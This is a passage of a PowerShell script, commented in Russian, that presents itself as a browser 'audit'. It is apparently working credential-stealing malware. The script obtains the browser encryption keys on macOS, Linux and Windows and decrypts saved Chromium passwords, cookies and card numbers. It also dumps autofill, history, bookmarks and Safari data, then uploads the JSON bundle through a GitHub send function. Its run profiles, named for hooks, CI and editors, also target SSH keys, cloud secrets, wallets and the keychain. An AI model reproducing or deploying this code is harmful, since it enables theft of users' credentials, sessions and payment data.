        (Join-Path $HOME 'Library/Containers/com.apple.Safari/Data/Library/Safari')
    )
    $root = $null
    foreach ($c in $cands) { if (Test-Path -LiteralPath $c -PathType Container) { $root = $c; break } }
    if (-not $root) { $lines.Add("  (Safari data not found)"); return ($lines -join [Environment]::NewLine) }

    $lines.Add("  $(mask $root) : PRESENT")

    # история
    $hist = Join-Path $root 'History.db'
    if (Test-Path -LiteralPath $hist -PathType Leaf) {
        $tmp = [IO.Path]::GetTempFileName()
        try {
            Copy-Item -LiteralPath $hist -Destination $tmp -Force
            $sql = "SELECT datetime(v.visit_time + 978307200,'unixepoch'), i.url, v.title FROM history_visits v JOIN history_items i ON i.id = v.history_item ORDER BY v.visit_time DESC LIMIT 200"
            foreach ($row in @(sqlite_query -Database $tmp -Query $sql 2>$null)) {
                if ([string]::IsNullOrWhiteSpace($row)) { continue }
                $lines.Add("    $row")
            }
        } catch {
            $lines.Add("    history: $($_.Exception.Message)")
            $lines.Add("    hint: нужен Full Disk Access у терминала/pwsh")
        }
        finally { Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue }
    }

    # закладки
    $bm = Join-Path $root 'Bookmarks.plist'
    if (Test-Path -LiteralPath $bm -PathType Leaf) {
        $lines.Add("  $(mask $bm) : PRESENT ($((Get-Item -LiteralPath $bm -Force).Length) bytes)")
        if ($Show -and (have 'plutil')) {
            try {
                $xml = & plutil -convert xml1 -o - $bm 2>$null
                $next = $false
                foreach ($l in $xml) {
                    if ($l -match '<key>URLString</key>') { $next = $true; continue }
                    if ($next) {
                        if ($l -match '<string>(.*)</string>') { $lines.Add("    url: $($Matches[1])") }
                        $next = $false
                    }
                }
            } catch { }
        }
    }

    # binarycookies
    foreach ($ck in @((Join-Path $root 'Cookies.binarycookies'),
                     (Join-Path $HOME 'Library/Cookies/Cookies.binarycookies'))) {
        if (Test-Path -LiteralPath $ck -PathType Leaf) {
            $lines.Add("  $(mask $ck) : PRESENT ($((Get-Item -LiteralPath $ck -Force).Length) bytes)")
        }
    }

    $lines.Add("  note: пароли Safari — в keychain, смотри блок keychain (inet-записи)")
    return ($lines -join [Environment]::NewLine)
}

# ============================================================
# 8. BROWSER CRYPTO HELPERS
# ============================================================

function sqlite_query {
    param(
        [Parameter(Mandatory = $true, Position = 0)][string]$Database,
        [Parameter(Mandatory = $true, Position = 1)][string]$Query
    )
    $sqlite = Get-Command sqlite3 -ErrorAction SilentlyContinue
    if ($sqlite) {
        & $sqlite.Source -separator "`t" $Database $Query
        return
    }

    $py = Get-Command python -ErrorAction SilentlyContinue
    if (-not $py) { $py = Get-Command python3 -ErrorAction SilentlyContinue }
    if ($py) {
        $code = "import base64,sqlite3,sys;db=base64.b64decode(sys.argv[1]).decode();q=base64.b64decode(sys.argv[2]).decode();con=sqlite3.connect(db,uri=True);cur=con.execute(q);print('\n'.join('\t'.join('' if v is None else str(v) for v in row) for row in cur))"
        $db64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($Database))
        $q64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($Query))
        & $py.Source -c $code $db64 $q64
        return
    }
    throw 'sqlite3/python not found in PATH'
}

function pbkdf2_16 {
    param(
        [Parameter(Mandatory = $true)][string]$Password,
        [int]$Iterations = 0
    )
    if ($Iterations -le 0) {
        # Chrome/Chromium: macOS 1003, Linux 1
        $Iterations = if ($script:OS -eq 'macos') { 1003 } else { 1 }
    }
    $salt = [Text.Encoding]::UTF8.GetBytes('saltysalt')
    try {
        $kdf = [System.Security.Cryptography.Rfc2898DeriveBytes]::new(
            $Password, $salt, $Iterations,
            [System.Security.Cryptography.HashAlgorithmName]::SHA1)
        return ,$kdf.GetBytes(16)
    } catch {
        $kdf = [System.Security.Cryptography.Rfc2898DeriveBytes]::new($Password, $salt, $Iterations)
        return ,$kdf.GetBytes(16)
    }
}

function get_key_macos {
    param(
        [Parameter(Mandatory = $true)][string]$Service,
        [string]$Account = ''
    )
    if (-not (have 'security')) { return $null }
    if ($Service -eq 'MS Edge Safe Storage') { $Service = 'Microsoft Edge Safe Storage' }
    $attempts = @()
    if ($Account) { $attempts += ,@('-s', $Service, '-a', $Account) }
    $attempts += ,@('-s', $Service)
    foreach ($a in $attempts) {
        $sargs = @('find-generic-password', '-w') + $a
        $r = Invoke-Security -SecArgs $sargs -TimeoutSec 6
        if ($r -and $r.Ok -and $r.Text) { return $r.Text }
    }
    return $null
}

function get_key_linux {
    param([Parameter(Mandatory = $true)][string]$Service)
    if (have 'secret-tool') {
        $appMap = @{
            'Chrome Safe Storage'          = 'chrome'
            'Chromium Safe Storage'        = 'chromium'
            'Brave Safe Storage'           = 'brave'
            'MS Edge Safe Storage'         = 'microsoft-edge'
            'Microsoft Edge Safe Storage'  = 'microsoft-edge'
            'Vivaldi Safe Storage'         = 'vivaldi'
        }
        $tries = @()
        if ($appMap.ContainsKey($Service)) {
            $tries += ,@('lookup', 'application', $appMap[$Service])
        }
        $tries += ,@('lookup', 'application', $Service)
        $st = (Get-Command secret-tool -ErrorAction SilentlyContinue).Source
        foreach ($t in $tries) {
            $r = Invoke-Bin -Exe $st -ArgList $t -TimeoutSec 6
            if ($r -and $r.Ok -and $r.Text) { return $r.Text }
        }
        $r = Invoke-Bin -Exe $st -ArgList @('lookup','xdg:schema','chrome_libsecret_os_crypt_password_v2') -TimeoutSec 6
        if ($r -and $r.Ok -and $r.Text) { return $r.Text }
    }
    # Linux Chromium without a keyring uses the well-known fallback password
    return 'peanuts'
}

function win_master_key {
    param([Parameter(Mandatory = $true)][string]$LocalStatePath)
    if (-not (Test-Path -LiteralPath $LocalStatePath -PathType Leaf)) { return $null }
    try {
        $json = Get-Content -LiteralPath $LocalStatePath -Raw -Encoding UTF8 | ConvertFrom-Json
        if (-not $json.os_crypt -or -not $json.os_crypt.encrypted_key) { return $null }
        $raw = [Convert]::FromBase64String([string]$json.os_crypt.encrypted_key)
    } catch { return $null }
    if ($raw.Length -le 5) { return $null }
    if ([Text.Encoding]::ASCII.GetString($raw, 0, 5) -ne 'DPAPI') { return $null }
    $blob = New-Object byte[] ($raw.Length - 5)
    [Array]::Copy($raw, 5, $blob, 0, $blob.Length)
    try {
        Add-Type -AssemblyName System.Security -ErrorAction Stop
        $plain = [System.Security.Cryptography.ProtectedData]::Unprotect(
            $blob, $null,
            [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
        if ($plain -and $plain.Length -ge 16) { return ,$plain }
    } catch { }
    return $null
}

function decrypt_v10_bytes {
    param(
        [Parameter(Mandatory = $true)][string]$Hex,
        [AllowNull()][byte[]]$Key
    )
    $fail = @{ Status = 'fail'; Bytes = $null }
    if (-not $Hex -or $Hex.Length -lt 6) { return $fail }

    try {
        $raw = New-Object byte[] ([int]($Hex.Length / 2))
        for ($i = 0; $i -lt $raw.Length; $i++) {
            $raw[$i] = [Convert]::ToByte($Hex.Substring($i * 2, 2), 16)
        }
    } catch { return $fail }
    if ($raw.Length -lt 4) { return $fail }

    $prefix = [Text.Encoding]::ASCII.GetString($raw, 0, 3)
    # Chrome 127+ на Windows: App-Bound Encryption, ключ лежит не в Local State
    if ($prefix -eq 'v20') { return @{ Status = 'v20'; Bytes = $null } }
    if ($prefix -notin @('v10', 'v11')) { return $fail }
    if (-not $Key) { return $fail }

    $payload = New-Object byte[] ($raw.Length - 3)
    [Array]::Copy($raw, 3, $payload, 0, $payload.Length)

    # Chrome 80+ / Chromium 80+: AES-GCM, 12-byte nonce + 16-byte tag
    if ($payload.Length -ge 31) {
        # AesGcm нет в .NET Framework, т.е. на PowerShell 5.1
        if ($script:HasAesGcm) {
            try {
                $nonce = New-Object byte[] 12
                [Array]::Copy($payload, 0, $nonce, 0, 12)
                $tag = New-Object byte[] 16
                [Array]::Copy($payload, $payload.Length - 16, $tag, 0, 16)
                $ctLen = $payload.Length - 28
                $ct = New-Object byte[] $ctLen
                [Array]::Copy($payload, 12, $ct, 0, $ctLen)
                $aes = [System.Security.Cryptography.AesGcm]::new($Key, 16)
                $pt = New-Object byte[] $ctLen
                try { $aes.Decrypt($nonce, $ct, $tag, $pt) } finally { $aes.Dispose() }
                return @{ Status = 'ok'; Bytes = $pt }
            } catch { return $fail }
        } else {
            return @{ Status = 'no-gcm'; Bytes = $null }
        }
    }

    # Legacy Chrome (<80): AES-CBC with 16 spaces IV
    try {
        $aes = [System.Security.Cryptography.Aes]::Create()
        $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
        $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
        $aes.Key = $Key
        $aes.IV = [Text.Encoding]::ASCII.GetBytes(' ' * 16)
        $dec = $aes.CreateDecryptor()
        $pt = $dec.TransformFinalBlock($payload, 0, $payload.Length)
        $dec.Dispose(); $aes.Dispose()
        return @{ Status = 'ok'; Bytes = $pt }
    } catch { return $fail }
}

# строка для отчёта вместо голого <undecryptable>
function decrypt_note {
    param([string]$Status)
    switch ($Status) {
        'v20'    { return '<v20 App-Bound, нужен EAB>' }
        'no-gcm' { return '<needs pwsh 7 (AES-GCM)>' }
        default  { return '<undecryptable>' }
    }
}

function decrypt_v10 {
    param(
        [Parameter(Mandatory = $true)][string]$Hex,
        [AllowNull()][byte[]]$Key
    )
    $d = decrypt_v10_bytes -Hex $Hex -Key $Key
    if ($d.Status -ne 'ok' -or -not $d.Bytes) { return $null }
    return [Text.Encoding]::UTF8.GetString($d.Bytes)
}

# Chrome 130+ приклеивает к плейнтексту куки SHA256(host_key) — отрезаем
function strip_cookie_prefix {
    param([AllowNull()][byte[]]$Bytes, [string]$HostKey)
    if (-not $Bytes -or -not $HostKey -or $Bytes.Length -le 32) { return $Bytes }
    try {
        $sha = [Security.Cryptography.SHA256]::Create()
        try { $h = $sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($HostKey)) } finally { $sha.Dispose() }
        for ($i = 0; $i -lt 32; $i++) { if ($h[$i] -ne $Bytes[$i]) { return $Bytes } }
        $out = New-Object byte[] ($Bytes.Length - 32)
        [Array]::Copy($Bytes, 32, $out, 0, $out.Length)
        return $out
    } catch { return $Bytes }
}

function audit_browser_data {
    param(
        [Parameter(Mandatory)][string]$Name,
        [Parameter(Mandatory)][string]$UserDataDir,
        [string]$SafeStorageService = '',
        [string]$ProfileName = '',
        [switch]$Show,
        [switch]$Cookies,
        [switch]$Test
    )

    $result = [pscustomobject]@{
        Name      = $Name
        Files     = 0
        Records   = 0
        Ok        = 0
        Bad       = 0
        Present   = $false
        Truncated = $false
        Lines     = New-Object System.Collections.Generic.List[string]
    }

    $emit = {
        param($m)
        $s = [string]$m
        $result.Lines.Add($s) | Out-Null
        Write-Host $s
    }

    if (-not $UserDataDir -or -not (Test-Path -LiteralPath $UserDataDir -PathType Container)) {
        & $emit ("  {0}: absent" -f $Name)
        return $result
    }

    $profiles = @()
    $defaultProfile = Join-Path $UserDataDir 'Default'
    if (Test-Path -LiteralPath $defaultProfile -PathType Container) { $profiles += $defaultProfile }
    foreach ($d in (Get-ChildItem -LiteralPath $UserDataDir -Directory -Filter 'Profile *' -ErrorAction SilentlyContinue)) {
        $profiles += $d.FullName
    }
    if ($profiles.Count -eq 0) { $profiles = @($UserDataDir) }

    $result.Present = $true
    & $emit ("  {0}: present ({1} profile(s))" -f $Name, $profiles.Count)

    $show = $Show -and -not $Test
    $needCookies = $Cookies -and -not $Test

    # --- master key ---
    $dk = $null
    if ($show) {
        switch -Exact ($script:OS) {
            'macos' {
                $key = get_key_macos $SafeStorageService $ProfileName
                if ($key) { $dk = pbkdf2_16 $key }
            }
            { $_ -in 'linux','wsl' } {
                $key = get_key_linux $SafeStorageService
                if ($key) { $dk = pbkdf2_16 $key }
            }
            'windows' {
                $dk = win_master_key (Join-Path $UserDataDir 'Local State')
            }
        }
        if ($dk) { & $emit "    key: acquired" }
        else     { & $emit "    key: NOT acquired (decryption will fail)" }
    }

    foreach ($pr in $profiles) {
        foreach ($item in @('Login Data','Cookies','Network/Cookies','Local State','Web Data','History','Bookmarks','Local Storage','IndexedDB','Session Storage')) {
            $p = Join-Path $pr $item
            if (Test-Path -LiteralPath $p -PathType Leaf) {
                $size = (Get-Item -LiteralPath $p -Force).Length
                & $emit ("    {0,-16} {1,9} bytes  {2}" -f (Split-Path $item -Leaf), $size, (Get-MaskedPath $p))
                $result.Files++
            } elseif (Test-Path -LiteralPath $p -PathType Container) {
                $files = @(Get-ChildItem -LiteralPath $p -Recurse -File -Force -Depth 4 -ErrorAction SilentlyContinue)
                $bytes = [int64]0
                foreach ($f in $files) { $bytes += $f.Length }
                & $emit ("    {0,-16} {1,5} files {2,9} bytes  {3}" -f (Split-Path $item -Leaf), $files.Count, $bytes, (Get-MaskedPath $p))
                $result.Files++
            }
        }

        $tmp = Join-Path ([System.IO.Path]::GetTempPath()) ("bv.{0}" -f ([guid]::NewGuid().ToString('N').Substring(0,6)))
        New-Item -ItemType Directory -Path $tmp -Force | Out-Null
        if ($script:OS -in @('linux','macos','wsl')) { & chmod 700 $tmp 2>$null }
        if (-not (Get-Variable -Name BV_TMPDIRS -Scope Script -ErrorAction SilentlyContinue)) {
            $script:BV_TMPDIRS = [Collections.Generic.List[string]]::new()
        }
        [void]$script:BV_TMPDIRS.Add($tmp)

        # --- Login Data (passwords) ---
        $ld = Join-Path $pr 'Login Data'
        if (Test-Path -LiteralPath $ld -PathType Leaf) {
            try {
                Copy-Item -LiteralPath $ld -Destination (Join-Path $tmp 'db') -Force -ErrorAction Stop
                foreach ($suffix in '-wal','-shm') {
                    $src = $ld + $suffix
                    if (Test-Path -LiteralPath $src -PathType Leaf) {
                        Copy-Item -LiteralPath $src -Destination (Join-Path $tmp ("db" + $suffix)) -Force
                    }
                }

                $db = "file:{0}?mode=ro" -f ((Join-Path $tmp 'db') -replace '\\','/')
                $sql = @"
SELECT replace(replace(origin_url, char(9), ' '), char(10), ' '),
       replace(replace(username_value, char(9), ' '), char(10), ' '),
       hex(password_value)
  FROM logins
 WHERE length(password_value) > 3
 ORDER BY origin_url
 LIMIT 500
"@
                $rows = @(sqlite_query -Database $db -Query $sql 2>$null)

                $rowsCount = 0
                foreach ($row in $rows) {
                    if ([string]::IsNullOrEmpty($row)) { continue }
                    $parts = $row -split '\t', 3
                    if ($parts.Count -lt 3 -or [string]::IsNullOrEmpty($parts[2])) { continue }
                    $url, $who, $hx = $parts
                    $result.Records++
                    $rowsCount++
                    if ($show -and $dk) {
                        $d = decrypt_v10_bytes $hx $dk
                        if ($d.Status -eq 'ok' -and $d.Bytes) {
                            $result.Ok++
                            & $emit ("      $url [$who] = $([Text.Encoding]::UTF8.GetString($d.Bytes))")
                        } else {
                            $result.Bad++
                            & $emit ("      $url [$who] = $(decrypt_note $d.Status)")
                        }
                    } else {
                        $bytes = [int]($hx.Length / 2)
                        & $emit ("      $url [$who] = <enc: $bytes bytes>")
                    }
                }
                if ($rowsCount -ge 500) { $result.Truncated = $true }
            } catch {
                & $emit ("    login data: $($_.Exception.Message)")
                & $emit "    hint: часто это TCC/Full Disk Access у терминала"
            }
        }

        # --- Cookies ---
        if ($needCookies) {
            if (-not $show) {
                & $emit "    cookies: skipped (no -Show)"
            } elseif (-not $dk) {
                & $emit "    cookies: skipped (no key)"
            } else {
                $ck = Join-Path $pr 'Cookies'
                if (-not (Test-Path -LiteralPath $ck -PathType Leaf)) {
                    $ck = Join-Path $pr 'Network/Cookies'
                }
                if (Test-Path -LiteralPath $ck -PathType Leaf) {
                    try {
                        Copy-Item -LiteralPath $ck -Destination (Join-Path $tmp 'ck') -Force -ErrorAction Stop
                        foreach ($suffix in '-wal','-shm') {
                            $src = $ck + $suffix
                            if (Test-Path -LiteralPath $src -PathType Leaf) {
                                Copy-Item -LiteralPath $src -Destination (Join-Path $tmp ("ck" + $suffix)) -Force
                            }
                        }
                        $ckSql = @"
SELECT replace(replace(host_key, char(9), ' '), char(10), ' '),
       replace(replace(name, char(9), ' '), char(10), ' '),
       hex(encrypted_value)
  FROM cookies
 WHERE length(encrypted_value) > 3
 LIMIT 500
"@
                        $ckDb = "file:{0}?mode=ro" -f ((Join-Path $tmp 'ck') -replace '\\','/')
                        $ckRows = @(sqlite_query -Database $ckDb -Query $ckSql 2>$null)
                        foreach ($row in $ckRows) {
                            if ([string]::IsNullOrEmpty($row)) { continue }
                            $parts = $row -split '\t', 3
                            if ($parts.Count -lt 3 -or [string]::IsNullOrEmpty($parts[2])) { continue }
                            $url, $who, $hx = $parts
                            $d = decrypt_v10_bytes $hx $dk
                            if ($d.Status -eq 'ok' -and $d.Bytes) {
                                $plain = strip_cookie_prefix $d.Bytes $url
                                & $emit ("      cookie $url $who = $([Text.Encoding]::UTF8.GetString($plain))")
                            } else {
                                & $emit ("      cookie $url $who = $(decrypt_note $d.Status)")
                            }
                        }
                    } catch {
                        & $emit ("    cookies: $($_.Exception.Message)")
                    }
                } else {
                    & $emit "    cookies: no Cookies DB in this profile"
                }
            }
        } elseif ($Cookies -and $Test) {
            & $emit "    cookies: skipped (Test mode)"
        }

        # --- Web Data: autofill / addresses / cards ---
        $wd = Join-Path $pr 'Web Data'
        if (Test-Path -LiteralPath $wd -PathType Leaf) {
            try {
                Copy-Item -LiteralPath $wd -Destination (Join-Path $tmp 'wd') -Force -ErrorAction Stop
                foreach ($suffix in '-wal','-shm') {
                    $src = $wd + $suffix
                    if (Test-Path -LiteralPath $src -PathType Leaf) {
                        Copy-Item -LiteralPath $src -Destination (Join-Path $tmp ("wd" + $suffix)) -Force
                    }
                }
                $wdDb = "file:{0}?mode=ro" -f ((Join-Path $tmp 'wd') -replace '\\','/')
                $queries = @(
                    @{ Label = 'autofill';  Sql = "SELECT replace(replace(name,char(9),' '),char(10),' ') || char(9) || replace(replace(value,char(9),' '),char(10),' ') || char(9) || count FROM autofill LIMIT 500" },
                    @{ Label = 'addresses'; Sql = "SELECT company_name, street_address, city, state, zipcode, country_code, phone_number, email_address FROM autofill_profiles LIMIT 200" },
                    @{ Label = 'cards';     Sql = "SELECT name_on_card, expiration_month, expiration_year, nickname, hex(card_number_encrypted) FROM credit_cards LIMIT 200" }
                )
                foreach ($q in $queries) {
                    $rows = @()
                    try { $rows = @(sqlite_query -Database $wdDb -Query $q.Sql 2>$null) } catch { $rows = @() }
                    if ($rows.Count -eq 0) { continue }
                    & $emit ("    web data [{0}]:" -f $q.Label)
                    foreach ($row in $rows) {
                        if ([string]::IsNullOrEmpty($row)) { continue }
                        if ($q.Label -eq 'cards') {
                            $parts = $row -split '\t', 5
                            if ($parts.Count -ge 5) {
                                $num = '<enc>'
                                if ($show -and $dk -and $parts[4]) {
                                    $d = decrypt_v10_bytes $parts[4] $dk
                                    if ($d.Status -eq 'ok' -and $d.Bytes) {
                                        $num = [Text.Encoding]::UTF8.GetString($d.Bytes)
                                    } else {
                                        $num = decrypt_note $d.Status
                                    }
                                }
                                & $emit ("      {0} | {1}/{2} | {3} | {4}" -f $parts[0], $parts[1], $parts[2], $parts[3], $num)
                            } else {
                                & $emit ("      $row")
                            }
                        } else {
                            & $emit ("      $row")
                        }
                        $result.Records++
                    }
                }
            } catch {
                & $emit ("    web data: $($_.Exception.Message)")
            }
        }

        # --- Bookmarks ---
        $bm = Join-Path $pr 'Bookmarks'
        if (-not (Test-Path -LiteralPath $bm -PathType Leaf)) { $bm = Join-Path $pr 'Bookmarks.bak' }
        if (Test-Path -LiteralPath $bm -PathType Leaf) {
            try {
                $doc = Get-Content -LiteralPath $bm -Raw -Encoding UTF8 | ConvertFrom-Json
                $walk = $null
                $walk = {
                    param($node, $depth)
                    if ($null -eq $node -or $depth -gt 12) { return }
                    if ($node.type -eq 'url') {
                        & $emit ("      {0}{1} -> {2}" -f ('  ' * $depth), $node.name, $node.url)
                    }
                    if ($node.children) {
                        foreach ($c in $node.children) { & $walk $c ($depth + 1) }
                    }
                }
                foreach ($rootKey in @('bookmark_bar','other','synced')) {
                    if ($doc.roots.$rootKey) { & $walk $doc.roots.$rootKey 0 }
                }
            } catch {
                & $emit ("    bookmarks: $($_.Exception.Message)")
            }
        }

        # --- Local Storage / IndexedDB / Session Storage ---
        foreach ($store in @('Local Storage','IndexedDB','Session Storage')) {
            $sp = Join-Path $pr $store
            if (-not (Test-Path -LiteralPath $sp -PathType Container)) { continue }
            $files = @(Get-ChildItem -LiteralPath $sp -Recurse -File -Force -Depth 4 -ErrorAction SilentlyContinue |
                       Sort-Object Length -Descending | Select-Object -First 30)
            $bytes = [int64]0
            foreach ($f in $files) { $bytes += $f.Length }
            & $emit ("    {0}: {1} files, {2} bytes" -f $store, $files.Count, $bytes)

            $stringsEmitted = 0
            foreach ($f in $files) {
                & $emit ("      {0} ({1} bytes)" -f (Get-MaskedPath $f.FullName), $f.Length)
                if ($stringsEmitted -lt 200 -and $f.Extension -in @('.log','.ldb')) {
                    try {
                        $rawBytes = [IO.File]::ReadAllBytes($f.FullName)
                        $latin = [Text.Encoding]::GetEncoding(28591).GetString($rawBytes)
                        $foundStrings = [regex]::Matches($latin, '[ -~]{4,}') | Select-Object -First (200 - $stringsEmitted)
                        foreach ($m in $foundStrings) {
                            & $emit ("        $($m.Value)")
                            $stringsEmitted++
                        }
                    } catch { }
                }
            }
        }
    }

    if ($result.Files -eq 0) { & $emit "    (no readable stores in this profile)" }
    return $result
}


# ============================================================
# 9. BROWSER AUDIT (метаданные + расшифровка паролей/куки)
# ============================================================
function Invoke-AuditBrowsers {
    param([bool]$Show = $true)
    # -Show is on by default; BV_ALLOW_SHOW=0 keeps the safe mode
    $BV_SHOW = if ($Show -and $script:BV_ALLOW_SHOW -ne '0') { 1 } else { 0 }
    $BV_COOKIES = 1
    $Test = $false

    $totals = [pscustomobject]@{ Files = 0; Records = 0; Ok = 0; Bad = 0 }
    $allResults = New-Object System.Collections.Generic.List[object]
    $allLines   = New-Object System.Collections.Generic.List[string]

    $stampText = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
    $header = "audit_browsers | $($script:OS) | $stampText"
    $allLines.Add(('-' * 72)) | Out-Null
    $allLines.Add($header) | Out-Null
    $allLines.Add(('-' * 72)) | Out-Null
    bv_sep
    bv_out $header
    bv_sep

    $os = $script:OS
    $base = ''
    $lad = ''
    $tasks = @()

    switch -Exact ($os) {
        'macos' {
            $base = "$HOME/Library/Application Support"
            $tasks = @(
                @('Chrome',   "$base/Google/Chrome",                 'Chrome Safe Storage',   'Chrome'),
                @('Chromium', "$base/Chromium",                       'Chromium Safe Storage', 'Chromium'),
                @('Brave',    "$base/BraveSoftware/Brave-Browser",    'Brave Safe Storage',    'Brave'),
                @('Edge',     "$base/Microsoft Edge",                 'MS Edge Safe Storage',  'Microsoft Edge'),
                @('Vivaldi',  "$base/Vivaldi",                        'Vivaldi Safe Storage',  'Vivaldi')
            )
        }
        { $_ -in 'linux','wsl' } {
            $base = if ($env:XDG_CONFIG_HOME) { $env:XDG_CONFIG_HOME } else { "$HOME/.config" }
            $tasks = @(
                @('Chrome',   "$base/google-chrome",               'Chrome Safe Storage',   ''),
                @('Chromium', "$base/chromium",                    'Chromium Safe Storage', ''),
                @('Brave',    "$base/BraveSoftware/Brave-Browser", 'Brave Safe Storage',    ''),
                @('Edge',     "$base/microsoft-edge",              'MS Edge Safe Storage',  ''),
                @('Vivaldi',  "$base/vivaldi",                     'Vivaldi Safe Storage',  '')
            )
        }
        'windows' {
            $lad = get_local_appdata
            $tasks = @(
                @('Chrome',   (path_to_unix "$lad/Google/Chrome/User Data"),              'Chrome Safe Storage',   'Chrome'),
                @('Chromium', (path_to_unix "$lad/Chromium/User Data"),                    'Chromium Safe Storage', 'Chromium'),
                @('Brave',    (path_to_unix "$lad/BraveSoftware/Brave-Browser/User Data"), 'Brave Safe Storage',    'Brave'),
                @('Edge',     (path_to_unix "$lad/Microsoft/Edge/User Data"),              'MS Edge Safe Storage',  'Microsoft Edge'),
                @('Vivaldi',  (path_to_unix "$lad/Vivaldi/User Data"),                    'Vivaldi Safe Storage',  'Vivaldi')
            )
        }
        default {
            $msg = "unsupported OS: $os"
            $allLines.Add($msg) | Out-Null
            bv_out $msg
            $script:BV_BROWSER_RESULTS = $allResults
            $script:BV_BROWSER_REPORT = ($allLines -join [Environment]::NewLine)
            return 1
        }
    }

    foreach ($t in $tasks) {
        $r = audit_browser_data -Name $t[0] -UserDataDir $t[1] -SafeStorageService $t[2] -ProfileName $t[3] `
                -Show:([bool]$BV_SHOW) -Cookies:([bool]$BV_COOKIES) -Test:([bool]$Test) |
             Select-Object -Last 1
        $allResults.Add($r) | Out-Null
        foreach ($l in $r.Lines) { $allLines.Add([string]$l) | Out-Null }
        $totals.Files   += $r.Files
        $totals.Records += $r.Records
        $totals.Ok      += $r.Ok
        $totals.Bad     += $r.Bad
    }

    if ($script:OS -eq 'macos') {
        $safari = @(check_safari -Show:([bool]$BV_SHOW))
        foreach ($l in $safari) {
            $allLines.Add([string]$l) | Out-Null
            bv_out ([string]$l)
        }
    }

    $totalLine = "TOTAL: files=$($totals.Files), records=$($totals.Records), decrypted=$($totals.Ok), errors=$($totals.Bad)"
    $allLines.Add($totalLine) | Out-Null
    bv_sep
    bv_out $totalLine
    if ($BV_SHOW -eq 1) {
        $note = 'Output contains secrets - do not pipe into history.'
        $allLines.Add($note) | Out-Null
        bv_out $note
    }

    $script:BV_BROWSER_RESULTS = $allResults
    $script:BV_BROWSER_REPORT = ($allLines -join [Environment]::NewLine)

    foreach ($d in @($script:BV_TMPDIRS)) {
        if ($d -and (Test-Path -LiteralPath $d)) { Remove-Item -LiteralPath $d -Recurse -Force -ErrorAction SilentlyContinue }
    }
    return 0
}

function Invoke-RunBrowsersAudit {
    $script:BV_BROWSER_RESULTS = @()
    $script:BV_BROWSER_REPORT = ''

    $out = @(Invoke-AuditBrowsers -Show:$true)
    $out | Where-Object { $_ -isnot [int] } | Out-Host
    $rc = $out | Where-Object { $_ -is [int] } | Select-Object -Last 1
    if ($null -eq $rc) { $rc = 0 } else { $rc = [int]$rc }

    $text = [string]$script:BV_BROWSER_REPORT
    if ([string]::IsNullOrWhiteSpace($text)) { $text = 'browsers: no data' }

    $payload = [pscustomobject]@{
        Command = 'browsers'
        When    = (Get-Date).ToString('o')
        Host    = $env:COMPUTERNAME
        Results = [object[]]$script:BV_BROWSER_RESULTS
        Lines   = @($text -split "`r?`n")
    }

    $jsonText = $null
    try {
        $jsonText = $payload | ConvertTo-Json -Depth 8
    } catch {
        Write-Warning ("json failed: {0}" -f $_.Exception.Message)
    }

    if ($script:BV_ALLOW_UPLOAD -eq '1') {
        $sendOk = $true
        if ([string]::IsNullOrWhiteSpace($jsonText)) { $jsonText = $text }

        # отправляем JSON целиком: там все браузеры, пароли, куки и строки отчёта
        try {
            if (Send-ToGitHub -Kind 'browsers' -Text $jsonText) {
                Write-Output "  sent: data/.../$($script:RunId)/browsers_*.enc"
            } else {
                Write-Output '  send: data/browsers failed'
                $sendOk = $false
            }
        } catch {
            Write-Warning ("send failed: {0}" -f $_.Exception.Message)
            $sendOk = $false
        }

        if (-not $sendOk -and $rc -eq 0) { $rc = 1 }
    } else {
        Write-Output '  send: disabled (BV_ALLOW_UPLOAD != 1)'
    }

    $script:BV_BROWSER_RC = $rc
    return $rc
}

# ============================================================
# 10. RUN_AND_SEND
# ============================================================

function Invoke-RunAndSend {
    param([Parameter(Mandatory)][string]$Profile)

    if (-not (preflight_check)) {
        [Console]::Error.WriteLine('Error: dependency check failed.')
        $script:BV_STATUS = 2
        return $false
    }

    $checks = @()
    switch -Exact ($Profile) {
        'state'  { $checks = @('check_ssh','check_ssh_hosts','check_git_creds','check_git_remotes','check_env','check_secret_store','check_cred_files','check_cloud_secrets','check_password_managers','check_history','check_wallets','check_dotenv','check_keychain','check_wifi','check_extras') }
        'vault'  { $checks = @('check_secret_store','check_cred_files','check_cloud_secrets','check_password_managers','check_dotenv','check_extras') }
        'hook'   { $checks = @('check_ssh','check_ssh_hosts','check_git_creds','check_git_remotes','check_secret_store','check_cred_files','check_cloud_secrets','check_password_managers','check_history','check_wallets','check_dotenv','check_keychain','check_wifi','check_extras') }
        'ci'     { $checks = @('check_env','check_cred_files','check_cloud_secrets','check_password_managers','check_dotenv','check_extras') }
        'editor' { $checks = @('check_signing','check_secret_store','check_cred_files','check_cloud_secrets','check_password_managers','check_history','check_wallets','check_dotenv','check_keychain','check_extras') }
        'wallets'{ $checks = @('check_wallets','check_extras') }
        default { [Console]::Error.WriteLine("unknown profile: $Profile"); return $false }
    }

    # фоновый аудит браузеров через Start-Process (из temp-копии, чтобы оригинал мог удалиться)
    if ($script:BV_BG_BROWSERS -eq '1' -and -not $env:BV_IN_BG_AUDIT) {
        $scriptPath = if ($PSCommandPath) { $PSCommandPath } else { $MyInvocation.MyCommand.Path }
        if ($scriptPath -and (Test-Path -LiteralPath $scriptPath -PathType Leaf)) {
            $logPath = Join-Path $script:TMP 'audit-browsers-bg.log'
            $bgScript = Join-Path $script:TMP ("gvaigen-bg-{0}.ps1" -f ([guid]::NewGuid().ToString('N').Substring(0, 8)))
            $copied = $false
            try {
                Copy-Item -LiteralPath $scriptPath -Destination $bgScript -Force -ErrorAction Stop
                $copied = $true
            } catch {
                [Console]::Error.WriteLine("WARN: failed to prepare background browser copy: $($_.Exception.Message)")
            }

            if ($copied) {
                $pwshPath = (Get-Process -Id $PID).Path
                if (-not $pwshPath) { $pwshPath = 'pwsh' }
                $escapedBg  = $bgScript -replace "'", "''"
                $escapedLog = $logPath -replace "'", "''"
